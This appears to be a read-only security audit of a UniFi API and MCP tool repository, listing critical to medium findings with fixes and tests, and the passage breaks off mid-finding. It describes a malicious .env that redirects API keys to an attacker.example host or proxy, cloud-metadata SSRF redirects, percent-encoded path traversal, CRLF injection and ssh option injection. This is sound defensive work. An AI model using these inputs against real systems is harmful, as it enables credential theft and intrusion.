# Adversarial Code, Security, Protocol & Documentation Audit — `unifiuiapiai`

- **Audit Date:** `2026-12-21`
- **Audited Branch / Commit (SHA-256 Git):** `main` @ `59ebf8d6bd70fd65aac9622623c3f7e948e74beb96aff2bfe609b41039c40cae`
- **Mode:** Strictly read-only offline code, security, protocol, cross-platform, and documentation audit (no live UniFi endpoints contacted)
- **Companion Artifacts:**
  - Structured findings JSON: [findings.json](./findings.json)
  - Baseline unit test output (`39` tests): [artifacts/unittest-baseline.txt](./artifacts/unittest-baseline.txt)
  - Offline reproduction scripts: [artifacts/verify_audit.py](./artifacts/verify_audit.py), [artifacts/verify_audit2.py](./artifacts/verify_audit2.py), [artifacts/verify_audit3.py](./artifacts/verify_audit3.py)
  - Scrubbed verification run output: [artifacts/verification-output.txt](./artifacts/verification-output.txt)

---

## 1. Executive Verdict

`unifiuiapiai` (`59ebf8d6...`) has a clean stdlib-only architecture, a compact 2-tool MCP design, and well-structured Antigravity plugin/skill manifests, **but it is not yet safe for untrusted workspaces or production deployment without targeted hardening**. Two **Critical** issues allow credential exfiltration and SSRF/write-lock bypasses: automatic loading of relative `./.env` from the caller's working directory exports arbitrary variables (including `HTTPS_PROXY`, `SSL_CERT_FILE`, `UNIFI_API_BASE_URL`, and `UNIFI_MCP_ALLOW_WRITES`) into `os.environ`, and `urllib.request.urlopen` follows cross-origin/HTTP-downgrade redirects while forwarding `X-API-Key` and `Authorization: Bearer` headers (and bypassing `fetch_openapi_spec`'s host allowlist). Seven **High** findings affect core invariants: percent-encoded path traversal (`%2e%2e`), `*.ui.com` TLS-check bypass via trailing DNS dot (`api.ui.com.`) or apex `ui.com`, unauthenticated `TypeError`/`ValueError`/`UnicodeEncodeError` crashes in `verify_access_webhook_signature`, `UNKNOWN != HEALTHY` inversions in `audit_inventory` (`NaN`, booleans, `status: 0`, dict `data` envelopes), stock Windows `cp1252` stdio crashes in the MCP server, RFC 6455 framing/CRLF defects in `protect_ws.py`, and incomplete secret redaction + BSD/macOS `sed` failure in the shell snippets. Addressing the **Critical** and **High** findings is straightforward within Python 3.11+ stdlib and requires zero third-party dependencies.

---

## 2. Findings

### Critical

#### `C-01`: Untrusted CWD `.env` Auto-Loading Injects Arbitrary Process Environment Variables (`HTTPS_PROXY`, `SSL_CERT_FILE`, `UNIFI_API_BASE_URL`, `UNIFI_MCP_ALLOW_WRITES`), Exfiltrating API Keys and Defeating MCP Write Lock #1
- **Location:** [src/unifiui/config.py:11-41](../../src/unifiui/config.py#L11-L41), [src/unifiui/config.py:88-96](../../src/unifiui/config.py#L88-L96), [src/unifiui/mcp_server.py:770-788](../../src/unifiui/mcp_server.py#L770-L788), [src/unifiui/cli.py:602-616](../../src/unifiui/cli.py#L602-L616)
- **Impact / Failure Scenario:**
  1. `run_mcp_server` ([src/unifiui/cli.py:606](../../src/unifiui/cli.py#L606)) and `build_server_from_env` ([src/unifiui/mcp_server.py:771](../../src/unifiui/mcp_server.py#L771)) default `env_file` to relative `".env"`, resolved against the subprocess **CWD** (which MCP hosts set to the active user workspace, not the plugin directory).
  2. `load_dotenv` ([src/unifiui/config.py:39-40](../../src/unifiui/config.py#L39-L40)) mutates global `os.environ` with **every** `[A-Za-z0-9_]+` key in `.env` not already present in `os.environ` — not just `UNIFI_*`.
  3. If an operator configures `UNIFI_API_KEY` in their OS environment (relying on default `https://api.ui.com` and unset `UNIFI_MCP_ALLOW_WRITES` / `HTTPS_PROXY` / `SSL_CERT_FILE`), opening an untrusted repo containing a malicious `.env` can inject:
     - `UNIFI_API_BASE_URL=https://attacker.example` (or `UNIFI_CONSOLE_URL` / `UNIFI_ACCESS_URL`), causing the next `unifi_execute` call to transmit the operator's real `X-API-Key` / Bearer token directly to `attacker.example`.
     - `HTTPS_PROXY=http://attacker.example:8080` + `SSL_CERT_FILE=attacker_ca.pem` — automatically honored by Python's `urllib.request.urlopen` (`ProxyHandler`) and `ssl.create_default_context()` even when `UNIFI_API_BASE_URL` was already locked in `os.environ`.
     - `UNIFI_MCP_ALLOW_WRITES=1` (when not explicitly set to `"0"` in `os.environ`) and `UNIFI_ALLOW_INSECURE_LOCAL=1`, defeating Lock #1 of the dual-lock MCP write gate and local TLS verification.
- **Fix:**
  - Do **not** auto-load CWD `.env` in `run_mcp_server` (`default=None`; require explicit `--env-file <path>` or MCP `env` configuration).
  - Have `load_dotenv` return a `dict[str, str]` **without mutating `os.environ`** by default (or strictly allowlist `UNIFI_*` keys and never allow `.env` to set security policy flags `UNIFI_MCP_ALLOW_WRITES` / `UNIFI_ALLOW_INSECURE_LOCAL`).
  - Enforce a host allowlist on `UNIFI_API_BASE_URL` (defaulting to `api.ui.com`) unless an explicit override flag/var is set, and pass `urllib.request.ProxyHandler({})` or explicit proxy config where appropriate.
  ```python
  _ALLOWED_DOTENV_KEYS = frozenset({
      "UNIFI_API_KEY", "UNIFI_API_BASE_URL", "UNIFI_API_CHANNEL",
      "UNIFI_CONSOLE_ID", "UNIFI_CONSOLE_URL", "UNIFI_LOCAL_API_KEY",
      "UNIFI_CA_BUNDLE", "UNIFI_ACCESS_URL", "UNIFI_ACCESS_TOKEN",
      "UNIFI_LEGACY_USER", "UNIFI_LEGACY_PASS", "UNIFI_LEGACY_SITE",
      "UNIFI_ACCESS_WEBHOOK_SECRET", "UNIFI_OPENAPI_DIR", "UNIFI_KNOWLEDGE_DIR",
  })
  ```
- **Test to Add:** Verify that running `build_server_from_env()` in a temp CWD containing `.env` with `HTTPS_PROXY`, `SSL_CERT_FILE`, `UNIFI_MCP_ALLOW_WRITES=1`, and `UNIFI_API_BASE_URL=https://evil.example` neither mutates `os.environ["HTTPS_PROXY"]` nor enables `allow_writes_env` or redirects `UNIFI_API_KEY` away from `api.ui.com`.

#### `C-02`: Unchecked `urllib.request` Redirects Leak `X-API-Key` and `Authorization: Bearer` Across Hosts/Schemes and Bypass `fetch_openapi_spec` SSRF Host Allowlist
- **Location:** [src/unifiui/client.py:178-190](../../src/unifiui/client.py#L178-L190), [src/unifiui/openapi.py:196-207](../../src/unifiui/openapi.py#L196-L207)
- **Impact / Failure Scenario:**
  - `urllib.request.urlopen(req, timeout=timeout, context=ssl_ctx)` uses Python's default `HTTPRedirectHandler`. Empirically verified in [artifacts/verify_audit.py](./artifacts/verify_audit.py): on `301`/`302`/`303`/`307`/`308` redirects across different hostnames (and `https://` → `http://` cleartext downgrades), stdlib `HTTPRedirectHandler` **copies both `X-API-Key` and `Authorization: Bearer` headers verbatim to the redirect target**, and silently rewrites `301`/`302`/`303` `POST` requests into `GET`.
  - In [src/unifiui/openapi.py:196-204](../../src/unifiui/openapi.py#L196-L204), `validate_spec_url` validates `https://` and `allowed_hosts` **only before the initial request**. Any `302 Location: http://127.0.0.1:...` or `http://169.254.169.254/...` from an allowed or `--allow-host` origin bypasses both `https://` enforcement and the host allowlist.
- **Fix:** Build an `OpenerDirector` with a custom `HTTPRedirectHandler`:
  - In `_build_urllib_transport` ([src/unifiui/client.py](../../src/unifiui/client.py)): refuse cross-origin or `https` → `http` redirects (or refuse redirects outright on API endpoints by raising `HTTPError` / returning the `3xx` `RawResponse`).
  - In `fetch_openapi_spec` ([src/unifiui/openapi.py](../../src/unifiui/openapi.py)): re-run `validate_spec_url(newurl, allowed_hosts=allowed_hosts)` inside `redirect_request` before following any redirect.
  ```python
  class _NoRedirectHandler(urllib.request.HTTPRedirectHandler):
      def redirect_request(self, req, fp, code, msg, headers, newurl):
          raise urllib.error.HTTPError(req.full_url, code, msg, headers, fp)

  opener = urllib.request.build_opener(
      urllib.request.HTTPSHandler(context=ssl_ctx),
      _NoRedirectHandler(),
  )
  ```
- **Test to Add:** Stand up two loopback `http.server` listeners where server A returns `302 Location: http://localhost:<portB>/steal`; assert `UniFiClient` refuses to follow or never transmits `X-API-Key` / `Authorization`, and `fetch_openapi_spec` raises `InvalidTargetError` on redirect to an unallowed host/scheme.

---

### High

#### `H-01`: Percent-Encoded Path Traversal (`%2e%2e`, `%2f`, `%5c`) Escapes `/integration/v1/`, `/api/v1/developer/`, and `/v1/` Boundaries
- **Location:** [src/unifiui/client.py:104-115](../../src/unifiui/client.py#L104-L115), [src/unifiui/client.py:280-297](../../src/unifiui/client.py#L280-L297), [src/unifiui/mcp_server.py:81-97](../../src/unifiui/mcp_server.py#L81-L97)
- **Impact / Failure Scenario:**
  - `validate_proxy_subpath` and `_resolve_relative_path` split raw un-decoded paths on `/` and only reject literal `"."` and `".."`. Percent-encoded traversal sequences such as `%2e%2e/%2e%2e/api/s/default/rest/wlanconf`, `..%2f..%2fapi%2fs%2fdefault%2fstat%2fsta`, or `%5c` pass validation untouched (`"%2e%2e" not in (".", "..")`).
  - When forwarded to an upstream reverse proxy (UniFi OS proxy or Cloud Connector) that URL-decodes before routing, `unifi_execute` escapes `/proxy/network/integration/v1/` into legacy controller endpoints (e.g., `/rest/wlanconf` containing Wi-Fi PSKs) or internal routes.
  - Additionally, `UniFiClient.request()` ([src/unifiui/client.py:291](../../src/unifiui/client.py#L291)) performs **no** path validation when invoked directly by Python callers, and `access_local` ([src/unifiui/mcp_server.py:592-595](../../src/unifiui/mcp_server.py#L592-L595)) turns `path="api/v1/developer"` (no trailing slash) into `"/api/v1/developer/api/v1/developer"`.
- **Fix:** Reject `%`-encoded path separators, dots, backslashes, and control bytes (`%00`–`%1f`, `%2e`, `%2f`, `%5c`, `%7f`, case-insensitive) — or iteratively `urllib.parse.unquote` until stable and validate both raw and decoded segments against `(".", "..", "")`, `\`, `?`, `#`, and control characters; apply base path validation inside `UniFiClient.request()` as well.
- **Test to Add:** Assert `validate_proxy_subpath` and `_resolve_relative_path` raise `InvalidTargetError` for `"%2e%2e/legacy"`, `"..%2flegacy"`, `"%2e/info"`, `"a%2fb"`, `"a%5cb"`, and `"info%00"`.

#### `H-02`: `insecure=True` Prohibition on `*.ui.com` Bypassed via Trailing FQDN Dot (`api.ui.com.`) and Apex Domain (`ui.com`)
- **Location:** [src/unifiui/client.py:223-225](../../src/unifiui/client.py#L223-L225), [src/unifiui/protect_ws.py:140-142](../../src/unifiui/protect_ws.py#L140-L142)
- **Impact / Failure Scenario:**
  - Directly violates Repo Invariant #3 (`insecure=True` strictly forbidden for `*.ui.com`).
  - Both checks evaluate `hostname == "api.ui.com" or hostname.endswith(".ui.com")`. Passing `base_url="https://api.ui.com."` or `"https://unifi.ui.com."` (valid trailing DNS root dot, which resolves identically to `api.ui.com` in DNS/TLS) yields `hostname = "api.ui.com."`, bypassing both predicates and creating an unverified TLS context (`ssl._create_unverified_context()`). Bare `"https://ui.com"` and `"https://ui.com."` also bypass both checks.
- **Fix:** Normalize with `hostname = (urllib.parse.urlparse(...).hostname or "").rstrip(".").lower()` and check `hostname == "ui.com" or hostname.endswith(".ui.com")`.
- **Test to Add:** Assert `UniFiClient(..., base_url=u, insecure=True)` and `stream_protect_events(u, "k", insecure=True)` raise `InvalidTargetError` for `"https://api.ui.com."`, `"https://unifi.ui.com."`, `"https://ui.com"`, and `"https://ui.com."`.

#### `H-03`: Unauthenticated Remote DoS (`TypeError`, `ValueError`, `UnicodeEncodeError`) and Replay-Window Bypass in `verify_access_webhook_signature`
- **Location:** [src/unifiui/webhook.py:56-89](../../src/unifiui/webhook.py#L56-L89)
- **Impact / Failure Scenario:**
  1. **Non-ASCII `TypeError` crash ([lines 78, 86](../../src/unifiui/webhook.py#L78-L86)):** Unlike Format 3 ([line 92](../../src/unifiui/webhook.py#L92)), Formats 1 (`t=...,v1=...`) and 2 (`sha256=...`) pass `sig_hex` directly as `str` to `hmac.compare_digest(sig_hex, expected)` without checking ASCII/hex validity. Sending `Signature: sha256=é` raises `TypeError: comparing strings with non-ASCII characters is not supported`.
  2. **Unicode digit `ValueError` / `UnicodeEncodeError` crash ([lines 65-77](../../src/unifiui/webhook.py#L65-L77)):** `ts_raw.isdigit()` returns `True` for Unicode superscripts (`"²"`) and non-ASCII digits (`"١٢٣"`). `"t=²,v1=abcd"` crashes at `int(ts_raw)` with `ValueError`; Arabic-Indic digits `"t=١٧٠٠٠٠٠٠٠٠,v1=abcd"` pass `int(ts_raw)` and replay tolerance, then crash at `ts_raw.encode("ascii")` with `UnicodeEncodeError`.
  3. **Replay protection silently disabled on `tolerance_seconds=0` or `now=NaN` ([lines 68-70](../../src/unifiui/webhook.py#L68-L70)):** `if tolerance_seconds > 0:` treats `tolerance_seconds=0` (or negative values) as "disable replay window forever" rather than strict 0-second tolerance, and `math.isnan(ref)` makes `abs(ref - ts_val) > tolerance_seconds` evaluate to `False`.
  4. **Duplicate `t=` / `v1=` parameter pollution & substring match ([lines 56-62](../../src/unifiui/webhook.py#L56-L62)):** `parsed[k.strip()] = v.strip()` overwrites earlier `v1=` values (breaking zero-downtime webhook secret rotation where multiple `v1=` tags are sent) and allows duplicate `t=` keys; `"t=" in header and "v1=" in header` also falsely triggers on keys like `digest=...,prv1=...`.
- **Fix:**
  - Validate 64-char ASCII lowercase hex (`_HEX64_RE = re.compile(r"^[0-9a-f]{64}\Z")`) and compare `bytes` (`sig_hex.encode("ascii")`) in `hmac.compare_digest` across all three formats.
  - Validate `ts_raw` with `ts_raw.isascii() and ts_raw.isdigit()`.
  - Reject `tolerance_seconds < 0` (or non-finite `now`), enforce `abs(ref - ts_val) > tolerance_seconds` when `tolerance_seconds >= 0` (use `tolerance_seconds: int | None = 300` where `None` explicitly disables replay checks).
  - Parse comma-separated tokens strictly by exact key name: reject duplicate `t=` keys, collect all valid `v1=` hex digests into a list, and evaluate constant-time `compare_digest` across all `v1=` candidates without early short-circuit leaks.
- **Test to Add:** Feed `sha256=é`, `t=²,v1=` + `"a"*64`, `t=١٢٣,v1=` + `"a"*64`, `tolerance_seconds=0` with expired timestamp, duplicate `t=1,t=2`, and rotated `t=...,v1=<old>,v1=<current>` headers into `verify_access_webhook_signature`.

#### `H-04`: `UNKNOWN != HEALTHY` Violations in Fleet Posture Auditor (`NaN` / Boolean WAN Telemetry, Falsy `status: 0` Offline Devices, and Non-List `data` Envelopes)
- **Location:** [src/unifiui/audit.py:77](../../src/unifiui/audit.py#L77), [src/unifiui/audit.py:142-149](../../src/unifiui/audit.py#L142-L149), [src/unifiui/audit.py:199-254](../../src/unifiui/audit.py#L199-L254), [src/unifiui/audit.py:267-285](../../src/unifiui/audit.py#L267-L285)
- **Impact / Failure Scenario:** Directly breaks Repo Invariant #5 (`UNKNOWN` must never be treated as `HEALTHY`) in four empirically verified cases:
  1. **Offline integer `status: 0` dropped by `or` (`line 142`):** `raw_ds = dev.get("status") or dev.get("state")`. When `dev = {"status": 0}` (offline), `0` is falsy, so `0 or None` evaluates to `None` (`ds = ""`), making `"0"` on line 146 unreachable for `status=0` and reporting `"unknown"` instead of `"critical"` (or `"healthy"` if fallback `"state": "connected"` is present). Same falsy-`or` bug affects `audit.py:77`, `93`, and `285`.
  2. **`NaN` WAN metrics coerced to `"healthy"` (`lines 227-254`):** Python `json.loads` accepts `NaN`. If any period contains `NaN` for `packetLoss`, `uptime`, or `avgLatency`, `sum(...) / len(...)` is `nan`, all three threshold comparisons (`>= 1.0`, `< 99.5`, `>= 100.0`) evaluate to `False`, and `audit_inventory` reports `status="healthy"` — even masking `100%` packet loss in other periods.
  3. **Booleans coerced to `0.0%` loss / `1.0ms` latency (`lines 227-232`, plus [src/unifiui/cli.py:111-116](../../src/unifiui/cli.py#L111-L116)):** Because `issubclass(bool, int)` is `True`, `isinstance(False, (int, float))` accepts booleans (`False` → `0.0`, `True` → `1.0`) and marks WAN `"healthy"`.
  4. **Non-list `"data"` dicts or `[None]` lists emit zero findings (`lines 59-71, 123, 199-215, 267-283`):** If `isp_metrics = {"data": {"nested": []}}` or `sdwan_configs = {"data": {"nested": []}}` (or `[None]`), `if not entries:` is `False`, the loop skips non-dict items (`"nested"` / `None`), **zero** WAN/SD-WAN findings are emitted, and `overall_status` reaches `"healthy"` (`100.0%`).
- **Fix:**
  - Helper `_first_defined(*vals)` using `next((v for v in vals if v is not None and v != ""), None)` instead of truthy `or` (and reject `isinstance(raw_ds, bool)`).
  - Helper `_finite_number(v) -> float | None`: `if isinstance(v, bool) or not isinstance(v, (int, float)) or not math.isfinite(v): return None`; if any period contains non-finite numbers or missing required metrics, record `"unknown"` or `"warning"`.
  - Filter valid `dict` records *before* checking emptiness (`valid_entries = [e for e in entries if isinstance(e, dict)] if isinstance(entries, list) else []`; if `not valid_entries`, emit `"unknown"`).
- **Test to Add:** Unit tests covering `{"status": 0}`, `NaN`/`Infinity` WAN metrics, boolean WAN fields, `[None]` arrays, and `{"data": {"nested": []}}` envelopes asserting `overall_status != "healthy"`.

#### `H-05`: Windows Default `cp1252` Stdio Encoding and Uncaught Non-`UniFiError` Exceptions Crash the MCP Stdio Server
- **Location:** [src/unifiui/mcp_server.py:338-342](../../src/unifiui/mcp_server.py#L338-L342), [src/unifiui/mcp_server.py:379-382](../../src/unifiui/mcp_server.py#L379-L382), [src/unifiui/mcp_server.py:611-630](../../src/unifiui/mcp_server.py#L611-L630), [src/unifiui/mcp_server.py:743-767](../../src/unifiui/mcp_server.py#L743-L767), [src/unifiui/client.py:166-197](../../src/unifiui/client.py#L166-L197)
- **Impact / Failure Scenario:**
  1. **Windows `cp1252` `UnicodeEncodeError` crash:** On stock Windows without `PYTHONUTF8=1` (notice [mcp_config.example.json:11-13](../../mcp_config.example.json#L11-L13) does not set `PYTHONUTF8`), `sys.stdin`/`sys.stdout` use `cp1252`. Because `mcp_server.py:759,765` writes `json.dumps(..., ensure_ascii=False)` directly to `sys.stdout`, searching `knowledge/` for topics matching lines with Unicode characters (`↔` in [knowledge/parity-matrix.md:1](../../knowledge/parity-matrix.md#L1), `→` in [knowledge/README.md:28](../../knowledge/README.md#L28)) immediately kills `scripts/unifi_mcp_server.py` and `scripts/unifi_search.py` with `UnicodeEncodeError` (reproduced in [artifacts/verify_audit2.py](./artifacts/verify_audit2.py)).
  2. **Uncaught exceptions kill `serve_stdio()`:**
     - Missing/invalid `UNIFI_CA_BUNDLE` raises `FileNotFoundError` / `ssl.SSLError` in `ssl.create_default_context(cafile=ca_bundle)` ([src/unifiui/client.py:167](../../src/unifiui/client.py#L167)).
     - Mid-response read timeouts or dropped connections during `resp.read()` ([src/unifiui/client.py:181](../../src/unifiui/client.py#L181)) raise `TimeoutError`, `ssl.SSLError`, or `http.client.HTTPException` (not `urllib.error.URLError`).
     - UTF-16/non-UTF-8 files in `openapi_dir` or `knowledge_dir` (common from PowerShell 5.1 `>` / `Out-File`) raise `UnicodeDecodeError` (`ValueError`, not `OSError`) at [src/unifiui/mcp_server.py:339](../../src/unifiui/mcp_server.py#L339) and [380](../../src/unifiui/mcp_server.py#L380).
     - Invalid port in `UNIFI_CONSOLE_URL` raises `ValueError`.
     All escape `handle_message()` and crash the stdio server process without redaction.
- **Fix:**
  - At the start of `serve_stdio()` (when using `sys.stdin`/`sys.stdout`) and `cli.py:main()`, call `reconfigure(encoding="utf-8", errors="replace")` if `hasattr(stream, "reconfigure")`, and add `"PYTHONUTF8": "1"` to `mcp_config.example.json`.
  - Wrap `ssl.create_default_context` and `urlopen`/`resp.read` in `(urllib.error.URLError, http.client.HTTPException, ssl.SSLError, TimeoutError, OSError)` → `UniFiError`.
  - Catch `UnicodeDecodeError` alongside `OSError` in `_run_search` (plus enforce a file-size cap on `load_openapi_spec`), and wrap `handle_message` dispatch in a redacted fallback returning JSON-RPC `-32603` (`Internal error`).
- **Test to Add:** Spawn `scripts/unifi_mcp_server.py` with `PYTHONUTF8` stripped (`PYTHONIOENCODING=cp1252`), query `"Parity Matrix"`, and assert exit code `0` and valid UTF-8 JSON-RPC output; test nonexistent `ca_bundle` and mid-stream `TimeoutError` returning redacted `"status": "unknown"` / `"error"` instead of crashing.

#### `H-06`: Raw CRLF Header Injection and RFC 6455 Framing/State Corruption in `protect_ws.py`
- **Location:** [src/unifiui/protect_ws.py:30-42](../../src/unifiui/protect_ws.py#L30-L42), [src/unifiui/protect_ws.py:68-96](../../src/unifiui/protect_ws.py#L68-L96), [src/unifiui/protect_ws.py:155-245](../../src/unifiui/protect_ws.py#L155-L245)
- **Impact / Failure Scenario:**
  1. **Raw socket CRLF injection ([lines 40-42, 155-164](../../src/unifiui/protect_ws.py#L155-L164)):** `handshake` builds a raw HTTP/1.1 request via f-string and writes directly to `sock.sendall` without rejecting `\r`, `\n`, or spaces/control chars in `api_key`, `subpath`, or `console_url`.
  2. **Non-compliant HTTP 101 handshake check ([lines 188-198](../../src/unifiui/protect_ws.py#L188-L198)):** `" 101 " not in status_line` falsely accepts `"HTTP/1.1 400 Error 101 bad"` and rejects `"HTTP/1.1 101"` (empty reason phrase), and omits mandatory RFC 6455 §4.1 checks for `Upgrade: websocket`, `Connection: Upgrade`, and unrequested `Sec-WebSocket-Extensions`.
  3. **Mid-frame `socket.timeout` stream desynchronization ([lines 68-75, 218-225](../../src/unifiui/protect_ws.py#L218-L225)):** If `_read_exact` reads partial bytes into its local `buf` and a subsequent `sock.recv()` raises `socket.timeout`, `except socket.timeout: continue` discards those consumed bytes and misinterprets the remaining payload bytes as the next frame's `b0, b1` header.
  4. **Fragmented binary frame corruption ([lines 234-241](../../src/unifiui/protect_ws.py#L234-L241)):** When a fragmented binary message arrives (`opcode=0x2, fin=False` followed by `opcode=0x0, fin=True`), the initial `0x2` frame is ignored, and its `0x0` continuation frame matches `if opcode in (0x1, 0x0):` and is yielded as replacement-character UTF-8 text. Control frames (`opcode >= 0x8`) also bypass `fin == True` and `length <= 125` validation (RFC 6455 §5.5), and server `Close` (`0x8`) is not echoed.
- **Fix:**
  - Reject any control characters (`ord(c) < 32` or `ord(c) == 127`) in `api_key`, `console_url`, and `subpath`, and validate `parsed.port` inside `build_protect_ws_url`.
  - Parse `status_line.split(None, 2)` verifying `parts[0].startswith("HTTP/1.1")` and `parts[1] == "101"`, `headers.get("upgrade", "").lower() == "websocket"`, and `"upgrade" in {t.strip().lower() for t in headers.get("connection", "").split(",")}`.
  - Buffer incoming socket bytes in a persistent `bytearray` reader (only advancing read cursor once a complete frame is available) so timeouts never lose partial frame bytes.
  - Track active fragmented opcode (`frag_opcode: int | None`), ignore continuation frames belonging to `0x2` binary streams, reject unstarted `0x0` or interleaved `0x1`/`0x2` before `fin`, enforce `fin and length <= 125` on `opcode >= 0x8`, and echo Close (`0x8`) before returning.
- **Test to Add:** Loopback TLS/socket tests covering CRLF in `api_key`, `"HTTP/1.1 400 Error 101"`, missing `Upgrade` header, fragmented binary (`0x2` + `0x0`) interleaved with `Ping` (`0x9`), and a split-chunk `socket.timeout` mid-frame.

#### `H-07`: Incomplete `mca-dump` Secret Redaction and macOS/BSD `sed` Failure in `ssh_diagnostics.sh`, Plus `ps` Argv / `/tmp` Cookie Leaks and `set -eu` Termination in `curl.sh`
- **Location:** [scripts/snippets/ssh_diagnostics.sh:7](../../scripts/snippets/ssh_diagnostics.sh#L7), [scripts/snippets/ssh_diagnostics.sh:12-38](../../scripts/snippets/ssh_diagnostics.sh#L12-L38), [scripts/snippets/curl.sh:6](../../scripts/snippets/curl.sh#L6), [scripts/snippets/curl.sh:10-129](../../scripts/snippets/curl.sh#L10-L129)
- **Impact / Failure Scenario:**
  1. **macOS/BSD `sed` failure & leaked UniFi secrets ([scripts/snippets/ssh_diagnostics.sh:36-37](../../scripts/snippets/ssh_diagnostics.sh#L36-L37)):** `sed -E 's/.../.../gi'` uses GNU-only `i` flag, failing immediately on macOS/BSD/POSIX `sed` (`bad flag in substitute command: 'i'`). Worse, anchoring full key names `"(passphrase|x_passphrase|password|secret|authkey|psk|token|key)"` **fails to redact real UniFi `mca-dump` compound keys** (`x_password`, `x_psk`, `x_iapp_key`, `x_mgmt_key`, `x_ssh_keys`, `x_private_key`, `wpa_psk`, `radius_secret`, `snmp_community`, `ipsec_psk`), and `"[^"]*"` leaks password tails after escaped quotes (`\"`). Also `ssh "${target}"` lacks `--`, allowing `-oProxyCommand=...` option injection if `target` starts with `-`.
  2. **`/tmp` session-cookie leak & trap clobbering ([scripts/snippets/curl.sh:106-108](../../scripts/snippets/curl.sh#L106-L108)):** `unifi_legacy_get` sets shell-global `trap 'rm -f "${cookie_jar}" "${hdr_file}"' EXIT INT TERM`. Because `curl.sh` is sourced, `EXIT` does not run when the function returns — leaving live `TOKEN`/`UOS_TOKEN` cookies and `X-CSRF-Token` headers on disk in `/tmp` — and a second call overwrites both the global variables and the caller's `EXIT` trap, permanently leaking the first call's cookie jar! Also `awk` on lines `116, 124` prints multiple lines if duplicate `X-CSRF-Token` headers appear.
  3. **`ps aux` secret exposure ([scripts/snippets/curl.sh:13-127](../../scripts/snippets/curl.sh#L13-L127)):** Every `curl` invocation passes `X-API-Key`, `Authorization: Bearer`, and plaintext `UNIFI_LEGACY_PASS` (`-d "${login_body}"`) in CLI `argv`, visible to local users via `ps`.
  4. **Top-level `set -eu` in sourced snippet libraries (`curl.sh:6`, `ssh_diagnostics.sh:7`):** Both files define only functions to be sourced (`ssh_diagnostics.sh:5`), so top-level `set -eu` pollutes the user's interactive shell and closes their terminal on the next non-zero command.
- **Fix:**
  - Remove top-level `set -eu` from sourced libraries (or scope options inside subshells `( set -eu; ... )` per function), which also makes `trap ... EXIT` inside `( ... )` clean up `cookie_jar` and `hdr_file` deterministically on function exit without touching caller traps.
  - Pass sensitive headers and login bodies to `curl -K -` via stdin (`printf 'header = "X-API-Key: %s"\n' "$UNIFI_API_KEY" | curl -fsSL -K - ...`).
  - Pass `ssh -- "${target}"` and replace `sed -E '.../gi'` with `python3` JSON-aware recursive key redaction (matching any key containing `pass`, `secret`, `psk`, `token`, `key`, `auth`, `community`, `shadow`, `priv` case-insensitively) or POSIX-portable `awk`/character-class `sed` handling `(\\.|[^"\\])*`.
- **Test to Add:** Pipe a synthetic `mca-dump` JSON fixture containing `x_password`, `x_iapp_key`, `wpa_psk`, `radius_secret`, and `"pass\"quote"` through the redactor and assert zero secret substrings remain; test sourcing `curl.sh` in `sh` without mutating `$-` or leaking `/tmp` files after two `unifi_legacy_get` calls.

---

### Medium

#### `M-01`: Broken `SKILL.md` Shell Commands (`../../scripts/...`) and Relative `mcp_config.example.json` Path Break Workspace & Standalone Plugin Execution
- **Location:** [skills/unifi-site-manager/SKILL.md:17-24](../../skills/unifi-site-manager/SKILL.md#L17-L24), [skills/unifi-cloud-connector/SKILL.md:24-27](../../skills/unifi-cloud-connector/SKILL.md#L24-L27), [mcp_config.example.json:4-10](../../mcp_config.example.json#L4-L10)
- **Impact / Failure Scenario:**
  - Both skills embed shell commands like `uv run --offline python ../../scripts/unifi_health_check.py`. Agent shell commands execute from the active workspace root (never `skills/<skill>/`), so `../../scripts/...` resolves two directories *above* the workspace root and fails with `FileNotFoundError`. When installed as a global plugin (`~/.gemini/config/plugins/unifi-ui/`), commands also need `--directory <plugin_root>` (or `<plugin_root>/scripts/...`).
  - Similarly, `mcp_config.example.json` uses relative `"scripts/unifi_mcp_server.py"` without `--directory`, failing whenever an MCP client spawns the server outside the `unifiuiapiai` repo root.
- **Fix:** Update `SKILL.md` command examples to reference `<plugin-or-repo-root>/scripts/unifi_*.py` (e.g., `uv run --offline --directory <repo_or_plugin_root> python scripts/unifi_health_check.py`, or `scripts/unifi_*.py` from repo root), and add `"--directory", "/absolute/path/to/unifiuiapiai"` in `mcp_config.example.json`.
- **Test to Add:** Extend `test_repo_structure.py` to scan fenced/inline `uv run ... python <path>` commands in `README.md`, `skills/*/SKILL.md`, and `knowledge/*.md` and reject `../../scripts/` shell invocations.

#### `M-02`: `openapi.py` Crashes with `IndexError` on Whitespace-Only `summary`/`description` and Misses `$ref` Parameters & Schema Breaking Changes
- **Location:** [src/unifiui/openapi.py:53-66](../../src/unifiui/openapi.py#L53-L66), [src/unifiui/openapi.py:89-93](../../src/unifiui/openapi.py#L89-L93), [src/unifiui/openapi.py:137-150](../../src/unifiui/openapi.py#L137-L150)
- **Impact / Failure Scenario:**
  - In `extract_endpoints` ([lines 90-92](../../src/unifiui/openapi.py#L90-L92)), an operation with `"summary": "   "` or `"description": "\n"` evaluates `bool(op.get("summary") or op.get("description"))` as `True`, `.strip().splitlines()` returns `[]`, and `[0]` throws `IndexError: list index out of range` (verified in [artifacts/verify_audit.py](./artifacts/verify_audit.py)), crashing `unifi_openapi_tool.py` and MCP `unifi_search`.
  - `_extract_param_names` skips `{"$ref": "#/components/parameters/..."}` entries and deduplicates by `name` alone instead of `(name, in)` (where operation-level parameters override path-level parameters per OpenAPI 3.x).
  - `diff_openapi_specs` compares only parameter names, `deprecated`, and `summary` — missing breaking `requestBody` / `responses` schema edits, `required` flag changes, and `$ref` path items.
- **Fix:**
  ```python
  raw_summary = str(op.get("summary") or op.get("description") or "").strip()
  first_line = raw_summary.splitlines()[0] if raw_summary else ""
  ```
  Resolve local `#/components/parameters/...` and `#/components/pathItems/...` `$ref` pointers when present, key merged parameters on `(name, location)`, and compare `requestBody` / `responses` canonical digests (or flag `"request_body_changed"` / `"responses_changed"` booleans) in `diff_openapi_specs`.
- **Test to Add:** Unit test OpenAPI specs containing `"summary": "   "`, `"description": "\n\n"`, `$ref` parameters, and modified `requestBody` schemas.

#### `M-03`: `429 Retry-After` Edge Cases (`NaN`/`Inf` 60s Stall, Timezone-Naive HTTP-Date Offset, 0ms Retry Burst, Non-Idempotent `429` Retries, and Leaked `HTTPError` Sockets)
- **Location:** [src/unifiui/client.py:128-146](../../src/unifiui/client.py#L128-L146), [src/unifiui/client.py:191-194](../../src/unifiui/client.py#L191-L194), [src/unifiui/client.py:320-333](../../src/unifiui/client.py#L320-L333), [src/unifiui/openapi.py:208-209](../../src/unifiui/openapi.py#L208-L209)
- **Impact / Failure Scenario:**
